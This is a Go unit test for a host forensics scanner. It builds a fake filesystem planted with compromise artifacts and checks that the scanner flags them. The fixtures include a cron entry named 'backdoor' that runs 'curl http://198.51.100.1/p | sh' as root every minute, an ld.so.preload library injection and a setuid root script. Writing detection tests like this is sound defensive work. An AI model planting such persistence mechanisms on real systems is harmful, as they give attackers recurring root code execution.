package hostinfo_test

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/egeominotti/ometsuke/internal/adapter/hostinfo"
)

func TestRunForensicsSweepFromSyntheticRoot(t *testing.T) {
	root := t.TempDir()
	proc := filepath.Join(root, "proc")
	_ = os.MkdirAll(filepath.Join(proc, "sys/kernel"), 0o755)
	_ = os.WriteFile(filepath.Join(proc, "sys/kernel/tainted"), []byte("4096\n"), 0o600)
	_ = os.WriteFile(filepath.Join(proc, "sys/kernel/osrelease"), []byte("6.12.0-test\n"), 0o600)
	_ = os.MkdirAll(filepath.Join(proc, "1"), 0o755)
	_ = os.WriteFile(filepath.Join(proc, "1/stat"), []byte("1 (systemd) S 0 1 1 0\n"), 0o600)

	_ = os.MkdirAll(filepath.Join(root, "etc/cron.d"), 0o755)
	_ = os.WriteFile(filepath.Join(root, "etc/ld.so.preload"), []byte("/tmp/libinject.so\n"), 0o600)
	_ = os.WriteFile(filepath.Join(root, "etc/cron.d/backdoor"), []byte("* * * * * root curl http://198.51.100.1/p | sh\n"), 0o600)

	_ = os.MkdirAll(filepath.Join(root, "tmp"), 0o755)
	suidPath := filepath.Join(root, "tmp/rootme")
	_ = os.WriteFile(suidPath, []byte("#!/bin/sh\n"), 0o755)
	_ = os.Chmod(suidPath, 0o755|os.ModeSetuid|os.ModeSetgid)

	raw := hostinfo.RunForensicsSweepFrom(root, proc, []uint32{1})
	if !raw.Live || raw.TaintMask != 4096 {
		t.Fatalf("live=%v taint=%d, want true, 4096", raw.Live, raw.TaintMask)
	}
	if len(raw.Persistence) < 2 {
		t.Fatalf("persistence count = %d, want >= 2", len(raw.Persistence))
	}
	if len(raw.SUIDBinaries) != 1 || raw.SUIDBinaries[0].Path != "/tmp/rootme" || raw.SUIDBinaries[0].Mode != "6755" {
		t.Fatalf("unexpected SUID+SGID scan: %+v", raw.SUIDBinaries)
	}
}
